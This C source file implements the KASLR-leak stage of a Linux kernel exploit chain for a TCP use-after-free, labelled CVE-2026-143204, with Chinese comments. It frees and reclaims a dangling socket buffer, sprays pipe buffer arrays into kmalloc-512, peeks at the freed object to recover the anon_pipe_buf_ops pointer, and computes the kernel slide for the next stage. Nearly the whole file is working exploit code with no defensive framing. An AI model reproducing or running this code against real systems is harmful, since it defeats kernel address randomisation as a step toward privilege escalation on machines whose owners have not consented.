/* leak.c — CVE-2026-143204 UAF 读路径：pipe_buffer.ops → KASLR
 *
 * 链（V4bel/UAR full_run_leak_stage 移植，nomerge 适配）：
 *   1. aux pair（rx 挂同一热滤波器）：send L(80) 被 BPF 丢弃（FIONREAD=0 验证）。
 *   2. race 造 victim 悬挂 ofo root（V 被 purge，fclone 槽空）。
 *   3. close(q) abortive 后 aux send B(64) —— B 的 fclone skb2 重占 V 槽
 *      （同 cache），victim 悬挂指针现指向 B 的对象。
 *   4. connect(victim, AF_UNSPEC) "natural stale purge" → kfree_skb(B 对象)
 *      → B 对象回 fclone 槽，B head（kmalloc-512）释放。
 *   5. detach 滤波器 → L 重传入队 → consume L(80)。
 *   6. 384 条 pipe 扩容 + write 8193B：bufs 数组（kmalloc 桶可配）重占
 *      B head。
 *   7. MSG_PEEK aux.rx 读悬挂 B 对象：data 残留 = B head = bufs 数组
 *      → 扫 words 找 anon_pipe_buf_ops（nomerge 下不赌 +16 精确对齐）。
 *   8. slide = leaked - UAR_SYM_ANON_PIPE_BUF_OPS，必须 2MB 对齐。
 */
#include "uar.h"
#include "zyb419_syms.h"
#include <linux/filter.h>
#include <poll.h>
#include <sys/resource.h>

#ifndef IP_MINTTL
#define IP_MINTTL 21
#endif
#ifndef SO_DETACH_FILTER
#define SO_DETACH_FILTER 27
#endif

#define LEAK_LOST_SIZE      80U
#define LEAK_PIPE_COUNT     384U
#define LEAK_PIPE_BUFS      12U            /* 12*40=480 → kmalloc-512 */
#define LEAK_PIPE_SZ        (LEAK_PIPE_BUFS * 4096)
#define LEAK_PIPE_FILL      8193U

int  g_aux_tx = -1;
int  g_aux_rx = -1;
uint64_t g_kaslr_slide = 0;

/* ---- aux pair：普通 TCP 连接对，rx 挂热滤波器 ---- */
int uar_make_aux_pair(const struct sock_filter *filter,
                      struct sockaddr_in *bound_out)
{
    struct sockaddr_in addr = {
        .sin_family = AF_INET,
        .sin_addr.s_addr = htonl(INADDR_LOOPBACK),
        .sin_port = 0,
    };
    int lfd, tx, rx, one = 1;
    socklen_t al = sizeof(addr);

    lfd = socket(AF_INET, SOCK_STREAM, 0);
    if (lfd < 0)
        return -errno;
    setsockopt(lfd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
    if (bind(lfd, (struct sockaddr *)&addr, sizeof(addr)) != 0 ||
        listen(lfd, 1) != 0) {
        int e = errno;
        close(lfd);
        return -e;
    }
    getsockname(lfd, (struct sockaddr *)&addr, &al);
    tx = socket(AF_INET, SOCK_STREAM, 0);
    if (tx < 0) {
        close(lfd);
        return -errno;
    }
    setsockopt(tx, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one));
    if (connect(tx, (struct sockaddr *)&addr, sizeof(addr)) != 0) {
        int e = errno;
        close(lfd);
        close(tx);
        return -e;
    }
    rx = accept(lfd, NULL, NULL);
    close(lfd);
    if (rx < 0) {
        close(tx);
        return -errno;
    }
    setsockopt(rx, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one));
    struct sock_fprog bpf = {
        .len = 4096, /* BPF_MAXINSNS，与 fill_ofo_queue 的滤波器一致 */
        .filter = (struct sock_filter *)filter,
    };
    if (setsockopt(rx, SOL_SOCKET, SO_ATTACH_FILTER, &bpf, sizeof(bpf)) != 0) {
        int e = errno;
        close(tx);
        close(rx);
        return -e;
    }
    g_aux_tx = tx;
    g_aux_rx = rx;
    if (bound_out)
        *bound_out = addr;
    return 0;
}

static int send_once(int fd, const void *buf, size_t len)
{
    for (;;) {
        ssize_t n = send(fd, buf, len, MSG_DONTWAIT | MSG_NOSIGNAL);
        if (n == (ssize_t)len)
            return 0;
        if (n < 0 && (errno == EINTR || errno == EAGAIN)) {
            struct pollfd p = { .fd = fd, .events = POLLOUT };
            if (poll(&p, 1, 500) <= 0)
                return errno ? errno : ETIMEDOUT;
            continue;
        }
        return n < 0 ? errno : EIO;
    }
}

static int consume_exact(int fd, size_t len)
{
    unsigned char buf[256];
    while (len) {
        size_t chunk = len < sizeof(buf) ? len : sizeof(buf);
        ssize_t n = recv(fd, buf, chunk, 0);
        if (n <= 0) {
            if (n < 0 && errno == EINTR)
                continue;
            return errno ? errno : EIO;
        }
        len -= (size_t)n;
    }
    return 0;
}

static int wait_queued(int fd, int want, unsigned timeout_ms, int *queued)
{
    uint64_t dl = (uint64_t)timeout_ms * 1000000ULL;
    struct timespec ts0, ts;
    clock_gettime(CLOCK_MONOTONIC, &ts0);
    for (;;) {
        int q = 0;
        if (ioctl(fd, FIONREAD, &q) != 0)
            return errno;
        if (q >= want) {
            *queued = q;
            return 0;
        }
        clock_gettime(CLOCK_MONOTONIC, &ts);
        uint64_t el = (uint64_t)(ts.tv_sec - ts0.tv_sec) * 1000000000ULL +
                      (uint64_t)(ts.tv_nsec - ts0.tv_nsec);
        if (el > dl)
            return ETIMEDOUT;
        struct pollfd p = { .fd = fd, .events = POLLIN };
        poll(&p, 1, 50);
    }
}

/* ---- pipe spray：bufs 数组重占 B head ---- */
static int (*g_pipes)[2];
static unsigned g_pipes_made;

static int create_and_fill_pipes(void)
{
    unsigned made = 0, filled = 0;
    unsigned char *payload = malloc(LEAK_PIPE_FILL);
    if (!payload)
        return -1;
    memset(payload, 'P', LEAK_PIPE_FILL);

    g_pipes = calloc(LEAK_PIPE_COUNT, sizeof(*g_pipes));
    if (!g_pipes) {
        free(payload);
        return -1;
    }
    for (unsigned i = 0; i < LEAK_PIPE_COUNT; i++) {
        g_pipes[i][0] = g_pipes[i][1] = -1;
        if (pipe(g_pipes[i]) != 0)
            break;
        made++;
    }
    for (unsigned i = 0; i < made; i++) {
        if (fcntl(g_pipes[i][1], F_SETPIPE_SZ, LEAK_PIPE_SZ) != (int)LEAK_PIPE_SZ)
            continue;
        size_t off = 0;
        while (off < LEAK_PIPE_FILL) {
            ssize_t n = write(g_pipes[i][1], payload + off, LEAK_PIPE_FILL - off);
            if (n <= 0)
                break;
            off += (size_t)n;
        }
        if (off == LEAK_PIPE_FILL)
            filled++;
    }
    g_pipes_made = made;
    free(payload);
    UAR_LOG("pipe spray: made=%u filled=%u (bufs=%u x %zuB → kmalloc-512)",
            made, filled, LEAK_PIPE_BUFS, (size_t)40);
    return filled ? 0 : -1;
}

static void retire_pipes(void)
{
    if (!g_pipes)
        return;
    for (unsigned i = 0; i < g_pipes_made; i++) {
        if (g_pipes[i][0] >= 0)
            close(g_pipes[i][0]);
        if (g_pipes[i][1] >= 0)
            close(g_pipes[i][1]);
    }
    free(g_pipes);
    g_pipes = NULL;
    g_pipes_made = 0;
}

/* 扫 MSG_PEEK 载荷全部 qword，找 anon_pipe_buf_ops 运行时地址 */
static int scan_leak_payload(int fd, uint64_t *candidate)
{
    unsigned char data[LEAK_PIPE_FILL];
    ssize_t n;
    unsigned words;

    memset(data, 0, sizeof(data));
    n = recv(fd, data, sizeof(data), MSG_PEEK | MSG_DONTWAIT);
    if (n < 16)
        return errno ? errno : ENODATA;
    words = (unsigned)(n / 8);
    for (unsigned i = 0; i < words; i++) {
        uint64_t p;
        memcpy(&p, data + i * 8, 8);
        if ((p >> 48) != 0xffff)
            continue;
        uint64_t base = UAR_SYM_ANON_PIPE_BUF_OPS;
        if (p < base)
            continue;
        uint64_t disp = p - base;
        if (disp < UAR_KASLR_MAX && (disp & (UAR_KASLR_ALIGN - 1)) == 0) {
            *candidate = p;
            UAR_LOG("leak hit: words[%u]=0x%llx → slide=0x%llx",
                    i, (unsigned long long)p, (unsigned long long)disp);
            return 0;
        }
    }
    /* 兜底：整体上报首 qword 供真机调优 */
    uint64_t first;
    memcpy(&first, data, 8);
    UAR_LOG("leak miss: n=%zd first=0x%llx", n, (unsigned long long)first);
    return ENOENT;
}

int uar_leak_kaslr(void)
{
    struct linger abortive = { .l_onoff = 1, .l_linger = 0 };
    unsigned char lost[LEAK_LOST_SIZE], behind[64];
    int queued = 0, err;
    uint64_t candidate = 0;

    UAR_LOG("leak 阶段开始（race 悬挂态需已就绪）");
    if (g_victim_fd < 0 || g_aux_rx < 0) {
        UAR_LOG("前置未就绪（victim=%d aux_rx=%d）", g_victim_fd, g_aux_rx);
        return -1;
    }
    memset(lost, 'L', sizeof(lost));
    memset(behind, 'B', sizeof(behind));

    /* L 已在 race 前由 aux 线程发出并被 BPF 丢弃 —— 本函数做
     * B 重占 → stale purge → pipe spray → MSG_PEEK 收尾。 */

    /* q abortive close：释放 q 侧，为 B 腾出 fclone 槽 */
    if (g_q_fd >= 0) {
        setsockopt(g_q_fd, SOL_SOCKET, SO_LINGER, &abortive, sizeof(abortive));
        close(g_q_fd);
        g_q_fd = -1;
    }

    /* B(64) 重占 V 槽（fclone 同 cache），victim 悬挂指针 → B 对象 */
    if (send_once(g_aux_tx, behind, sizeof(behind)) != 0) {
        UAR_LOG("B 发送失败");
        return -1;
    }

    /* natural stale purge：悬挂树 purge → kfree_skb(B) → B head 释放 */
    {
        struct sockaddr unspec = { .sa_family = AF_UNSPEC };
        if (connect(g_victim_fd, &unspec, sizeof(unspec)) != 0)
            UAR_LOG("stale purge connect: %s（继续）", strerror(errno));
    }

    /* detach 滤波器 → L 重传入队 */
    {
        int dummy = 0;
        setsockopt(g_aux_rx, SOL_SOCKET, SO_DETACH_FILTER, &dummy, sizeof(dummy));
    }
    err = wait_queued(g_aux_rx, (int)(LEAK_LOST_SIZE + 64), 5000, &queued);
    if (err) {
        UAR_LOG("L/B 重传等待失败: %d", err);
        return -1;
    }

    /* RST shield */
    {
        int ttl = 200;
        setsockopt(g_aux_rx, IPPROTO_IP, IP_MINTTL, &ttl, sizeof(ttl));
    }

    /* 消费 L(80)：L 对象+head 正常释放 */
    err = consume_exact(g_aux_rx, LEAK_LOST_SIZE);
    if (err) {
        UAR_LOG("L 消费失败: %d", err);
        return -1;
    }

    /* pipe spray：bufs 重占 B head */
    if (create_and_fill_pipes() < 0) {
        UAR_LOG("pipe spray 失败");
        return -1;
    }

    /* MSG_PEEK 读悬挂 B：data 残留 = B head = bufs */
    err = scan_leak_payload(g_aux_rx, &candidate);
    retire_pipes();
    if (err) {
        UAR_LOG("MSG_PEEK 扫描失败: %d", err);
        return -1;
    }
    g_kaslr_slide = candidate - UAR_SYM_ANON_PIPE_BUF_OPS;
    g_state.kimage_text_base = UAR_IMAGE_BASE + g_kaslr_slide;
    g_state.sock_def_readable = candidate;
    g_state.stage = 2;
    UAR_LOG("KASLR 解除: slide=0x%llx image=0x%llx",
            (unsigned long long)g_kaslr_slide,
            (unsigned long long)g_state.kimage_text_base);
    return 0;
}
